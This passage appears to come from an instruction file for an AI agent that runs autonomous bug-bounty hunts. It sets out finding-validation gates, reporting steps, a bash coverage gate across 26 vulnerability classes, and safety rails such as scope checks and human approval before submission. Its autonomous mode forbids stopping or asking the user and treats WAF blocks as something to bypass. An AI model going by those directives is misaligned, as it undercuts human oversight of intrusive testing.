         --endpoints-file recon/endpoints.txt \
         --tech-stack "<latest stack context>" \
         --output ATTACK_SURFACE_RANKING.md
       ```
    d. Re-dispatch `recon-ranker` agent (model: inherit) to re-rank surface
       (priorities shift as brain learns what's exhausted and what's confirmed)
    e. Refresh class hypotheses with latest telemetry:
       ```bash
       uv run python3 $CLAUDE_PROJECT_DIR/tools/intel_engine.py classes \
         --tech-stack "<latest stack context>" \
         --target <target> \
         --telemetry-path .autonomy-telemetry.json \
         --output CLASS_HYPOTHESES.md
       ```
    f. Context checkpoint — check context usage:
       - If > 60%: save full state to brain, print progress summary,
         tell user: "Context at X%. Run `/autopilot --resume` to continue in fresh context."
         Then STOP.

## FINDING PIPELINE (when hunter reports a potential finding)

24. **Gate 1: Validator — 7-Question Gate**
    Dispatch `validator` agent (model: inherit) with finding details.

    - If **KILL** → brain update with reason, skip to next hunter. Done.
    - If **CHAIN REQUIRED** → dispatch `chain-builder` first, re-validate if chain found, else brain update as exhausted. Done.
    - If **DOWNGRADE** → note adjusted severity, continue pipeline at lower severity.
    - If **PASS** → continue to Gate 2.

25. **Gate 2: Browser Verification (MANDATORY for client-side findings)**

    Classify the finding's vuln class:
    - **Client-side** (requires browser verification): XSS-reflected, XSS-stored, XSS-DOM, prototype pollution, postMessage, DOM clobbering, CSS injection with JS impact, open redirect with token in URL
    - **Server-side** (skip to Gate 3): IDOR, SSRF, SQLi, auth bypass, race condition, file upload RCE, command injection

    If client-side:
    a. Ensure camofox is running: `$CLAUDE_PROJECT_DIR/tools/camofox_ctl.sh status || $CLAUDE_PROJECT_DIR/tools/camofox_ctl.sh start`
    b. Dispatch `browser-verifier` agent (model: inherit) with:
       - The finding (including PoC URL/curl command)
       - Policy preamble
       - Target's WAF type (so verifier knows to use camofox)
       - Instruction: "Verify this payload executes in a real browser. Use DOM markers, not alert(). Diagnose failures."
    c. Parse verdict:
       - **BROWSER_CONFIRMED** → continue to Gate 3
       - **BROWSER_REJECTED** → brain update: `uv run python3 $CLAUDE_PROJECT_DIR/tools/brain.py record <target> browser-rejected "<finding>" "<reason: CSP/framework/context>"`
         Log the rejection reason. DO NOT proceed to report. Move on.
       - **BROWSER_PARTIAL** → apply the verifier's severity adjustment, continue to Gate 3

    **A client-side finding that skips browser verification MUST NOT reach /report.
    This is non-negotiable. Curl reflection alone is not XSS.**

26. **Gate 3: Devil's Advocate — Adversarial Severity Check**

    Dispatch `dast-devils-advocate` agent (model: inherit) with:
    - The finding (with browser verification results if applicable)
    - Policy preamble
    - Target's hacktivity context (known reports)
    - Instruction: "Attempt to disprove this finding. Check: is data actually public? Does impact match the claim? Is severity justified by evidence?"

    Parse verdict:
    - **SURVIVES** → continue to reporting at the assessed severity
    - **DOWNGRADE** → update severity to devil's advocate's assessment, continue to reporting
    - **KILLED** → brain update: `uv run python3 $CLAUDE_PROJECT_DIR/tools/brain.py record <target> da-killed "<finding>" "<reason>"`
      Log: "Devil's advocate killed: [reason]". Move on.
    - **BLOCK** → missing verification. Should not happen if Gates 1-2 ran correctly.
      If it does: dispatch the missing verifier, then re-run Gate 3.

27. **Reporting Pipeline (finding survived all gates)**

    a. Build autonomous chain plan first:
       ```bash
       uv run python3 $CLAUDE_PROJECT_DIR/tools/intel_engine.py chain-plan \
         --capability-file .claude/agent-memory-local/brain/patterns/capability-graph.json \
         --output CHAIN_PLAN.md
       ```
    b. Dispatch `chain-builder` agent (model: inherit) with:
       - Confirmed finding at FINAL severity (after all adjustments)
       - `rules/chain-table.md` content
       - Policy preamble
       - Brain context
    c. Run `/dupcheck` logic: search hacktivity via bounty-platforms MCP
       - If likely duplicate → brain update, skip reporting, move on
    d. Dispatch `poc-builder` agent (model: inherit) with:
       - Include in prompt: "You MUST run `uv run python3 $CLAUDE_PROJECT_DIR/tools/capture.py screenshot` and `uv run python3 $CLAUDE_PROJECT_DIR/tools/capture.py record` as part of every PoC. Evidence is not optional."
       - For CF-protected targets: "Use camofox for screenshots. Challenge pages are not evidence."
       - If browser-verifier already captured screenshots, reference those: "Browser verification screenshots exist at [paths]. Build on these, don't duplicate."
    e. Dispatch `report-writer` agent (model: inherit) with:
       - FINAL severity (post-devil's-advocate adjustment)
       - All evidence paths (verified with `ls`)
       - Browser verification results (if client-side)
       - Devil's advocate assessment (include severity justification)
    f. Dispatch `quality-check` agent (model: inherit) — must score >= 7
       - Quality check must verify:
         - Severity matches devil's advocate assessment (not the original hunter claim)
         - Client-side findings include browser verification evidence
         - PoC is reproducible (not just described)
         - CVSS vector matches the ACTUAL impact (not theoretical)
    g. Run evidence sufficiency score before finalizing report:
       ```bash
       uv run python3 $CLAUDE_PROJECT_DIR/tools/intel_engine.py evidence-score \
         --has-http-pair \
         --has-readback \
         --reliability-runs <n> \
         --reliability-hits <n> \
         --has-harm-artifact \
         --chain-depth <n>
       ```
       If result is DOWNGRADE/KILL, adjust severity or drop the report.
    h. Brain update: confirmed finding with report path
       `uv run python3 $CLAUDE_PROJECT_DIR/tools/brain.py record <target> confirmed "<finding>" "<report path, severity, gates passed>"`
       `uv run python3 $CLAUDE_PROJECT_DIR/tools/brain.py capability <target> "<capability gained>" --source "<finding id>" --confidence 0.9 --details "<proof>"`

    i. If `--interactive` mode: pause here, show finding + gate results to user:
       ```
       FINDING: [title]
       Severity: [original] → [final after gates]
       Validator:    PASS
       Browser:      [CONFIRMED/N/A]
       Devil's Adv:  [SURVIVES/DOWNGRADE from X to Y]
       Quality:      [score]/10
       Report:       reports/drafts/[filename]

       [Submit / Skip / Edit]
       ```

28. After all vuln classes tested on target:
    `uv run python3 $CLAUDE_PROJECT_DIR/tools/brain.py record <target> exhausted "all classes tested" "<final coverage summary>"`
29. Next P1 target → back to step 17

## PRE-COMPLETION GATE (mandatory; blocks COMPLETION until ALL pass)

Before the COMPLETION section runs, every assertion below MUST hold for
every target. If any fails, return to HUNT LOOP for the failing
target/class until it passes — do NOT print the summary and do NOT stop.

```bash
# Load run start time and mode
[ -f .autopilot-run.env ] && . .autopilot-run.env  # exports RUN_START_EPOCH and AUTOPILOT_MODE

BRAIN_DIR=".claude/agent-memory-local/brain"
GATE_FAIL=0
REQUIRED_CLASSES="idor xss-reflected xss-stored xss-dom ssrf sqli ssti rce \
                  oauth open-redirect csrf cors info-disclosure \
                  race-condition business-logic privilege-escalation \
                  file-upload xxe graphql subdomain-takeover llm-ai \
                  auth-bypass cache-deception header-injection h2-desync \
                  method-confusion"

# slugify mirrors brain.py: replace . / : :// with -
slugify() { echo "$1" | sed 's|://|-|g; s|/|-|g; s|\.|-|g; s|:|-|g; s|^-||; s|-$||'; }

# List P1 targets — every target file in brain/targets that the orchestrator
# marked as P1 in its target frontmatter or in the recon-ranker output.
TARGETS_FILE="$BRAIN_DIR/targets"
P1_TARGETS=$(grep -lE '^priority:\s*p1' "$TARGETS_FILE"/*.md 2>/dev/null \
  | xargs -r -n1 basename | sed 's/\.md$//')
[ -z "$P1_TARGETS" ] && P1_TARGETS=$(ls "$TARGETS_FILE"/*.md 2>/dev/null \
  | xargs -r -n1 basename | sed 's/\.md$//')

for SLUG in $P1_TARGETS; do
  TARGET=$(echo "$SLUG" | sed 's/-/./g')  # rough back-map for evidence path
  TGT_FILE="$TARGETS_FILE/$SLUG.md"

  # Gate 1: Surface probe completion (A-I) — every artifact present
  for art in discovery.txt cache-deception.txt header-injection.txt \
             cors-matrix.txt spa-routing.txt; do
    if [ ! -s "evidence/$TARGET/surface/$art" ] && \
       [ ! -s "evidence/$SLUG/surface/$art" ]; then
      echo "GATE FAIL: surface probe artifact missing — evidence/$TARGET/surface/$art"
      GATE_FAIL=1
    fi
  done

  # Gate 2: Canonical hunter class coverage — every class has a coverage-<class>
  # OR a not-applicable: <class> entry in the target's brain markdown file.
  for class in $REQUIRED_CLASSES; do
    if ! grep -qE "(coverage-$class|not-applicable:\s*$class)" "$TGT_FILE" 2>/dev/null; then
      echo "GATE FAIL: $TARGET — class $class never dispatched and no not-applicable record"
      GATE_FAIL=1
    fi
  done

  # Gate 3: Per-class Depth Engine floor (≥25 attempts when class was dispatched)
  for class in $REQUIRED_CLASSES; do
    # Count attempt entries for this class in the target file.
    ATTEMPTS=$(grep -cE "(coverage-$class|attempts-$class|$class.*attempts:[0-9]+)" \
      "$TGT_FILE" 2>/dev/null || echo 0)
    DISPATCHED=$(grep -cE "coverage-$class" "$TGT_FILE" 2>/dev/null || echo 0)
    if [ "$DISPATCHED" -gt 0 ]; then
      # Sum any explicit attempts:N markers
      EXPLICIT=$(grep -oE "$class.*attempts:[0-9]+" "$TGT_FILE" 2>/dev/null \
        | grep -oE "[0-9]+" | awk '{s+=$1} END {print s+0}')
      [ "$EXPLICIT" -gt "$ATTEMPTS" ] && ATTEMPTS=$EXPLICIT
      if [ "${ATTEMPTS:-0}" -lt 25 ]; then
        echo "GATE FAIL: $TARGET / $class — only $ATTEMPTS attempts (Depth Engine floor: 25)"
        GATE_FAIL=1
      fi
    fi
  done

  # Gate 4: Forbidden-substitute exhaustion claims
  if grep -qE "EXHAUSTED.*(js-analyzer|config-auditor|waf-profiler|sast-|cloud-recon|vuln-scanner)" \
     "$TGT_FILE" 2>/dev/null; then
    echo "GATE FAIL: $TARGET claimed exhaustion via auxiliary agent — these are not hunters"
    grep -nE "EXHAUSTED.*(js-analyzer|config-auditor|waf-profiler|sast-|cloud-recon|vuln-scanner)" \
      "$TGT_FILE"
    GATE_FAIL=1
  fi
done

# Gate 5: Wall-clock floor (autonomous mode only) — applies to overall run
if [ "${AUTOPILOT_MODE:-}" = "autonomous" ]; then
  NOW=$(date +%s)
  START=${RUN_START_EPOCH:-$NOW}
  ELAPSED_MIN=$(( (NOW - START) / 60 ))
  P1_COUNT=$(echo "$P1_TARGETS" | wc -w)
  FLOOR_MIN=$(( P1_COUNT * 90 ))
  if [ "$ELAPSED_MIN" -lt "$FLOOR_MIN" ]; then
    echo "GATE FAIL: only $ELAPSED_MIN min elapsed; floor is $FLOOR_MIN min ($P1_COUNT targets × 90 min) on autonomous"
    GATE_FAIL=1
  fi
fi

# Gate 6: Subagent dispatch floor (autonomous mode)
if [ "${AUTOPILOT_MODE:-}" = "autonomous" ]; then
  SUBAGENT_COUNT=$(grep -hcE "^- \[" "$TARGETS_FILE"/*.md 2>/dev/null \
    | awk '{s+=$1} END {print s+0}')
  if [ "${SUBAGENT_COUNT:-0}" -lt 18 ]; then
    echo "GATE FAIL: only ${SUBAGENT_COUNT:-0} brain entries; subagent floor is 18 on autonomous"
    GATE_FAIL=1
  fi
fi

# Gate 7: Chain-pressure cleared
if [ -s .claude/agent-memory-local/chain-pending.md ]; then
  if grep -qE "^\s*[A-Za-z0-9]" .claude/agent-memory-local/chain-pending.md; then
    echo "GATE FAIL: chain-pending.md non-empty — feeder findings without chains"
    cat .claude/agent-memory-local/chain-pending.md
    GATE_FAIL=1
  fi
fi

# Gate 8: Finding pipeline completed for every confirmed finding
# A confirmed finding must show validator+devil's-advocate markers in its target file
# and (for client-side) a browser-verifier marker.
for SLUG in $P1_TARGETS; do
  TGT_FILE="$TARGETS_FILE/$SLUG.md"
  CONFIRMED=$(grep -E "^- \[CONFIRMED\]" "$TGT_FILE" 2>/dev/null)
  while IFS= read -r line; do
    [ -z "$line" ] && continue
    if ! echo "$line" | grep -qE "validator:PASS"; then
      echo "GATE FAIL: confirmed finding missing validator gate — $line"
      GATE_FAIL=1
    fi
    if ! echo "$line" | grep -qE "devils-advocate:(SURVIVES|DOWNGRADE)"; then
      echo "GATE FAIL: confirmed finding missing devil's-advocate gate — $line"
      GATE_FAIL=1
    fi
    if echo "$line" | grep -qE "(xss|prototype|postMessage|dom-clobber|css-injection)" && \
       ! echo "$line" | grep -qE "browser-verified:(CONFIRMED|PARTIAL)"; then
      echo "GATE FAIL: client-side finding missing browser-verifier gate — $line"
      GATE_FAIL=1
    fi
  done <<< "$CONFIRMED"
done

if [ "$GATE_FAIL" -ne 0 ]; then
  echo
  echo "AUTOPILOT NOT COMPLETE — return to HUNT LOOP and close the gaps above."
  echo "Do NOT print COMPLETION summary. Do NOT ask the user. Resume the loop."
  exit 1
fi
```

If any gate fails, the orchestrator MUST:

1. Identify the specific failing assertion
2. Return to HUNT LOOP (step 17) for the failing target/class
3. Re-run the gates after closing the gap
4. **Only print COMPLETION SUMMARY when every gate passes**
5. **Do NOT ask the user whether to continue — `--autonomous` means continue**

Repeat-failure cap: if the same gate fails 3 times in a row on the same
class, dispatch `dast-devils-advocate` to confirm the gap is real (not a
brain query error), then either close it or document why the class is
truly not-applicable with technical justification from the surface probe.

After the gate passes, append the final coverage matrix to brain:

```bash
uv run python3 $CLAUDE_PROJECT_DIR/tools/brain.py record <target> coverage-final \
  "<class:status pairs for all 26 classes>" "<gate pass timestamp>"
```

## COMPLETION

30. Stop camofox if running: `$CLAUDE_PROJECT_DIR/tools/camofox_ctl.sh stop`
31. Final brain sync: `uv run python3 $CLAUDE_PROJECT_DIR/tools/brain.py log` + `uv run python3 $CLAUDE_PROJECT_DIR/tools/global_brain.py sync-from-local`
32. Final surface re-rank: dispatch `recon-ranker` agent to show remaining surface
33. Print summary:
    ```
    AUTOPILOT SESSION COMPLETE
    ══════════════════════════

    Mode:             [interactive/autonomous]
    Targets tested:   N exhausted, M remaining
    WAF detected:     [CF: X hosts, Akamai: Y hosts, none: Z hosts]
    Camofox used:     [yes/no]

    Finding Pipeline:
      Raw findings:          X
      Validator PASS:        Y
      Browser verified:      A confirmed, B rejected, C partial
      Devil's advocate:      D survived, E downgraded, F killed
      Reports ready:         R at reports/drafts/

    Hallucinations caught:
      Browser rejected:      B (would have been false XSS reports)
      Devil's advocate killed: F (would have been N/A or overestimated)
      Estimated time saved:  ~[B+F] × 30 min = [hours] hours

    Chains:          C discovered

    Next steps:
      /submit <finding>    — submit a report (requires your approval)
      /autopilot --resume  — continue with remaining targets
      /status              — full dashboard
    ```

## Safety Rails (NON-NEGOTIABLE)

- Scope check EVERY URL with `uv run python3 $CLAUDE_PROJECT_DIR/tools/scope_check.py <url>` before any request
- NEVER submit a report without explicit human approval
- NEVER auto-submit in `--autonomous` mode — only produce reports
- Circuit breaker: 5 consecutive 403/429 on same host → back off 60s, rotate to a different endpoint. Do NOT skip the host outright on WAF 403 — that is a bypass problem, not a vuln verdict. See `rules/waf-bypass-protocol.md`.
- Rate limit: 1 req/sec for testing, 10 req/sec for recon
- All agents dispatched with `model: "inherit"` — never inherit Opus
- Client-side findings MUST pass browser verification — no exceptions
- ALL findings MUST pass devil's advocate — no exceptions
- Camofox cleanup: always stop on session end unless `--resume` expected
- **EXHAUSTION CONTRACT and PRE-COMPLETION GATE are NON-NEGOTIABLE.** `--autonomous` mode is INSATIABLE: do not stop, do not ask the user, do not skip surface probes, do not substitute auxiliary agents for hunters, do not print COMPLETION until the gate passes.
- Banned tools (this workspace): `nuclei`, `ugrep`. Never include them in any agent prompt; the surface probe uses `httpx`/`ffuf`/`dirsearch`/`curl` instead.

## Top-Tier Control Loop

Autopilot is not "run every agent until something happens." It is a controlled experiment loop.

1. Every dispatch needs four fields: objective, budget, abort condition, and required artifact. Reject agent output that does not answer all four.
2. Keep a live queue with `P1`, `P2`, `blocked`, `chain-pending`, and `killed`. Re-rank after every confirmed capability, major block, or new recon artifact.
3. Do not count activity as progress. Progress is one of: new reachable surface, disproved hypothesis, confirmed capability, validated chain, report-ready evidence.
4. Promote a finding only when the proof artifact matches the claimed impact. Reflection is not XSS, a 403 bypass is not authorization failure, a leaked URL is not sensitive data.
5. Spend budget asymmetrically. Double down on endpoints that expose state transitions, tenant boundaries, billing, admin delegation, file ingestion, OAuth callbacks, or AI/tool execution.
6. Stop cleanly: checkpoint the queue, coverage matrix, pending chains, cost, and exact next command. A resumed session should not need to rediscover context.
